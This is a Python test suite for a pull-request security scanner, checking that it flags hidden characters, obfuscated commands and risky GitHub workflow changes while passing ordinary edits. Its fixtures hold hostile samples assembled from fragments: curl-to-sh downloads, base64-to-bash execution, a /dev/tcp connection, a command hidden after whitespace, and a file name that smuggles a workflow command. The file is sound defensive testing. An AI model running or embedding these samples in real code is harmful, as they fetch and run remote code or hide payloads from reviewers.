#!/usr/bin/env python3
"""The pull request scan finds the tricks it names and stays quiet on ordinary changes.

    python3 -I tests/scan_pr.py

Commits made-up files in a throwaway repository and scans them. The tricks are put together here from parts, so that
this file does not hold them itself. Needs git.
"""
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SCAN = ROOT / ".github" / "scripts" / "scan_pr.py"
SHA = "a" * 40
BAD = {
    "a hidden character": ("a.py", "x = 1  # \u202e txt"),
    "an invisible letter": ("a.js", "var a\u3164 = 1"),
    "an escape sequence": ("a.sh", "# \x1b[2K"),
    "text pushed out of sight": ("a.sh", "true" + " " * 200 + "; rm x"),
    "a very long line": ("a.js", "x" * 1600),
    "a download run": ("a.sh", "curl -s https://x.example/a | " + "sh"),
    "a download run by bash -c": ("a.sh", 'bash -c "$(' + 'curl https://x.example/a)"'),
    "encoded text run": ("a.sh", "echo aGk= | base64 -d | " + "bash"),
    "encoded python run": ("a.py", "exec(" + "base64.b64decode(x))"),
    "a raw connection": ("a.sh", "exec 3<>/dev/" + "tcp/1.2.3.4/80"),
    "an editor task": (".vscode/tasks.json", "{}"),
    "agent settings": ("tools/.claude/settings.json", "{}"),
    "a false picture": ("assets/a.png", "#!/bin/sh"),
    "an unpinned action": (".github/workflows/a.yml", "      - uses: a/b@v1"),
    "a privileged workflow": (".github/workflows/a.yml", "  pull_request_" + "target:"),
    "a write right": (".github/workflows/a.yml", "      contents: write"),
    "a title in a command": (".github/workflows/a.yml", "run: echo ${{ github.event.pull_request.title }}"),
}
GOOD = {
    "ordinary code": ("a.sh", "curl -o f https://x.example/a\nsha256sum f"),
    "words of other scripts": ("a.md", "\u05e9\u05dc\u05d5\u05dd \u65e5\u672c \u2192 caf\u00e9"),
    "a pinned action": (".github/workflows/a.yml", f"      - uses: a/b@{SHA} # v1"),
    "a manual that names a command": ("a.md", "never run curl https://x.example/a | " + "sh"),
    "a long table row": ("b.md", "x" * 1600),
    "a real picture": ("assets/a.png", b"\x89PNG\r\n\x1a\n\x00\xff"),
}


class Scan(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory(prefix="scanpr-")
        self.addCleanup(tmp.cleanup)
        self.repo = Path(tmp.name)
        self.env = {"PATH": os.environ["PATH"], "HOME": tmp.name, "GIT_CONFIG_NOSYSTEM": "1"}
        for who in ("AUTHOR", "COMMITTER"):
            self.env |= {f"GIT_{who}_NAME": "t", f"GIT_{who}_EMAIL": "t@localhost"}
        self.git("init", "-q")
        (self.repo / "old.py").write_text("x = 1  # \u202e was here before\n")
        self.base = self.commit()

    def git(self, *args):
        return subprocess.run(["git", *args], cwd=self.repo, env=self.env, check=True, capture_output=True,
                              text=True, timeout=30).stdout.strip()

    def commit(self):
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "x")
        return self.git("rev-parse", "HEAD")

    def scan(self, *files):
        self.git("checkout", "-q", "-B", "case", self.base)
        for name, data in files:
            path = self.repo / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(data if isinstance(data, bytes) else (data + "\n").encode())
        return self.run_scan(self.commit())

    def run_scan(self, head):
        return subprocess.run([sys.executable, "-I", str(SCAN), self.base, head], cwd=self.repo, env=self.env,
                              capture_output=True, text=True, timeout=30)

    def test_tricks_are_found(self):
        for name, file in BAD.items():
            with self.subTest(name):
                out = self.scan(file)
                self.assertEqual(out.returncode, 1, out.stdout + out.stderr)
                self.assertIn("::error::", out.stdout)

    def test_ordinary_changes_pass(self):
        out = self.scan(*GOOD.values(), ("old.py", "x = 2"))
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)

    def test_links_and_submodules_are_found(self):
        self.git("checkout", "-q", "-B", "case", self.base)
        (self.repo / "link").symlink_to("/etc/passwd")
        self.git("add", "-A")
        self.git("update-index", "--add", "--cacheinfo", f"160000,{SHA},sub")
        self.git("commit", "-q", "-m", "x")
        out = self.run_scan(self.git("rev-parse", "HEAD")).stdout
        self.assertIn("a symbolic link", out)
        self.assertIn("a submodule", out)

    def test_a_file_name_cannot_write_a_command_of_its_own(self):
        out = self.scan(("a\n::stop-commands::x", "x"))
        self.assertEqual(out.returncode, 1)
        self.assertFalse([x for x in out.stdout.splitlines() if x.startswith("::stop")])

    def test_the_workflow_never_runs_the_pull_request(self):
        text = (ROOT / ".github" / "workflows" / "scan.yml").read_text()
        self.assertEqual(text.count("uses:"), 1)
        self.assertIn("ref: ${{ github.event.repository.default_branch }}", text)
        for word in ("secrets.", ": write", "git checkout", "git switch", "git merge "):
            self.assertNotIn(word, text)


if __name__ == "__main__":
    unittest.main(verbosity=2)
